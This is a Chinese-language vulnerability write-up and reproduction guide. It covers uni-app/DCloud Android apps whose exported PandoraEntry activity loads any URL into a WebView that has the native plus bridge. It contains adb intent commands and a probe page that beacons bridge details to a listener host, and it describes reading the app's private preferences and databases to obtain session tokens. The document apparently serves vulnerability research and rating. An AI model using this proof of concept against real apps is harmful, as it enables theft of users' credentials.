# uni-app(DCloud) 安卓应用 io.dcloud.PandoraEntry 导出 Activity → 任意外部页面进入特权 WebView

## 结论

uni-app / DCloud 云打包的 Android 应用，其唯一导出入口
`io.dcloud.PandoraEntry`（实现类 `io.dcloud.PandoraEntryActivity`）接收
`android.intent.action.VIEW` 时，对 `intent.getData()` 不做 scheme / host /
appid 白名单校验，直接把 URL 交给应用主 WebView 载入。

同设备任意应用（或 adb）构造：

```
adb shell am start -n <PKG>/io.dcloud.PandoraEntry \
    -a android.intent.action.VIEW -d <任意 http(s) URL>
```

即可让该 URL 运行在受害应用的 WebView 中，约 2 秒后 DCloud plus 原生桥被注入到
这个第三方页面。验证者页面因此获得与应用自身页面同等的客户端能力面（io File
插件、camera、geolocation、payment 等）。

漏洞类别：untrusted-intent-to-privileged-webview（客户端权限边界越界）
定级：Medium —— 需同设备触发 / 受害者安装恶意或调试应用。
下游已闭合：该 WebView 内可用 File 插件读取应用私有 shared_prefs / databases
（见知识库条目 `uniapp-android-plusbridge-private-file-read-sharedprefs-db`，id 722），
因此实际影响为客户端私有凭据/会话 token 泄露，定级参考 high。

## 前置条件

1. 目标设备已安装该 uni-app 应用（本例 `uni.app.UNI5290AFD`，versionName 1.1.8）。
2. 投递方与本应用同设备：恶意应用、adb 调试者、或自动化测试框架。
3. 被载入的 URL 设备可达（局域网/公网/模拟器宿主机 10.0.2.2）。
4. 验证环境建议 Android 5.0.2 / API 21（本案例在此通过；API 24+ 可能因
   provider authority 冲突装不上，与本漏洞无关）。

## 第一步：静态确认导出组件

```
# 反编译清单里看 PandoraEntry 的 exported 与 intent-filter
aapt dump xmltree app.apk AndroidManifest.xml | grep -B5 -A15 'PandoraEntry'
```

判据：

- `android:exported="true"`（或 `0xffffffff`）；
- intent-filter 含 `android.intent.action.VIEW`；
- `<data>` 未限定 scheme/host（或只有宽泛的 scheme），说明 URL 完全由调用方决定。

装包后运行时可复核：

```
adb shell dumpsys package <PKG> | grep -A8 'io.dcloud.PandoraEntry'
```

## 第二步：安装

```
adb install -r app.apk
# 期望输出：Performing Push Install / pkg: /data/local/tmp/app.apk / Success
```

API 21 上无 `INSTALL_FAILED_CONFLICTING_PROVIDER`，可直接安装。
若在 API 24+ 报该错误，换 API 21 模拟器/设备即可（不是漏洞被修复）。

## 第三步：起验证者页面

`probe.html`（放在监听目录里）：

```html
<!doctype html>
<meta charset="utf-8">
<h1>probe</h1>
<script>
var LISTENER = 'http://10.0.2.2:18502';   // 模拟器里宿主机地址
function beacon(tag, extra) {
  var d = { tag: tag, url: location.href };
  try {
    d.plus = (typeof plus !== 'undefined');
    d._bridge = !!(window.plus && window.plus.isReady);
    d.keys = Object.keys(window.plus || {}).join(',');
  } catch (e) { d.err = String(e); }
  for (var k in (extra || {})) d[k] = extra[k];
  new Image().src = LISTENER + '/beacon?d=' + encodeURIComponent(JSON.stringify(d));
}
beacon('t0', {});
setInterval(function () { beacon('tick', {}); }, 2000);

// 主动调用 plus.io，证明桥不是仅注入而是可执行
setTimeout(function () {
  try {
    plus.io.resolveLocalFileSystemURL('_www/', function (e) {
      beacon('io_ok', { entry: e && e.fullPath });
    }, function (e) {
      beacon('io_err', { code: e && e.code, msg: e && e.message });
    });
  } catch (err) { beacon('io_throw', { err: String(err) }); }
}, 3000);
</script>
```

启动监听：

```
python3 -m http.server 18502
```

## 第四步：投递 Intent

```
adb shell am start -n <PKG>/io.dcloud.PandoraEntry \
    -a android.intent.action.VIEW \
    -d http://10.0.2.2:18502/probe.html
```

## 判据（三处交叉，缺一不算成立）

1. **前台 Activity**：`adb shell dumpsys window | grep mCurrentFocus` 显示
   `io.dcloud.PandoraEntryActivity`（不是系统浏览器）。
2. **服务端回显**：监听端先收到 1 次 `GET /probe.html`，随后每 2s 收到
   `GET /beacon`。本案例第 2 次起 beacon 持续为：

   ```json
   {"url":"http://10.0.2.2:18502/probe.html","plus":true,"br":true,
    "_bridge":true,
    "keys":"isReady,tools,bridge,obj,accelerometer,audio,barcode,cache,camera,contacts,downloader,gallery,geolocation,io,maps,messaging,ui,orientation,payment,push"}
   ```

   42 秒内 22 次，页面始终停在验证者 URL（未被应用自身首页替换）。
3. **logcat 落到 plus 插件实现**：

   ```
   adb logcat | grep -E 'FileFeatureImpl|DCVueBridgeAdapter|WXBridge'
   # AdaUniWebView.prompt → DCVueBridgeAdapter.execSync → WXBridge.callVueExecSync
   # → io.dcloud.js.file.FileFeatureImpl.execute
   ```

   证明 `plus.io` 调用真的进了原生插件代码，而不是 JS 侧空壳。

## 环境隔离对照

模拟器 iptables 仅放行 `10.0.2.2`，`ping 8.8.8.8` 100% packet loss，
排除外网页面/外部资源的干扰；beacon 全部来自本地监听端。

## 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `INSTALL_FAILED_CONFLICTING_PROVIDER` | 该云打包产物在 API 24+ 的 provider authority 冲突。换 API 21 设备/模拟器，或先卸载同源应用。 |
| `am start` 打开了浏览器或报 Activity not found | 组件名/包名写错。`dumpsys package <PKG>` 核对真实 Activity（`io.dcloud.PandoraEntry` 常有别名指向 `io.dcloud.PandoraEntryActivity`）。 |
| 页面正常打开但 `plus=false` | 桥注入有约 2s 延迟，至少观察 2~3 个 beacon 周期；另确认 mCurrentFocus 是 PandoraEntryActivity 而非外部浏览器。 |
| 一直收不到 `/probe.html` | URL 设备不可达。模拟器用 `10.0.2.2` 映射宿主机；先 `adb shell curl` 或 `ping` 确认。 |
| 装了但应用闪退 | 该 AVD 的 ABI/系统版本不匹配；优先用与 APK 声明一致的 API 21 x86 镜像。 |

## 影响边界

- **已闭合（本条）**：同设备应用 → 受害者应用特权 WebView + 完整 plus 桥（含 io File
  插件）上下文，外部页面可持续在该上下文执行。
- **已闭合（下游，见条目 722）**：读取应用私有凭据/沙箱文件。`_bridge.prompt` 的
  `pdr:["File","readAsText",true|"readAsBase64"]` 与 `plus.io.resolveLocalFileSystemURL`
  + `FileReader` 可读 `/data/data/<PKG>/shared_prefs/*.xml` 与 `databases/*`（SQLite 整库），
  实测取到会话/存储 token；仅拒绝 `../` 穿越形态（code 10）。FileProvider 不对外部 uid 开放。
- 定级：本条（仅桥注入）Medium；叠加 722 的私有凭据读取后按 High 报（需同设备触发，
  不是远端零交互）。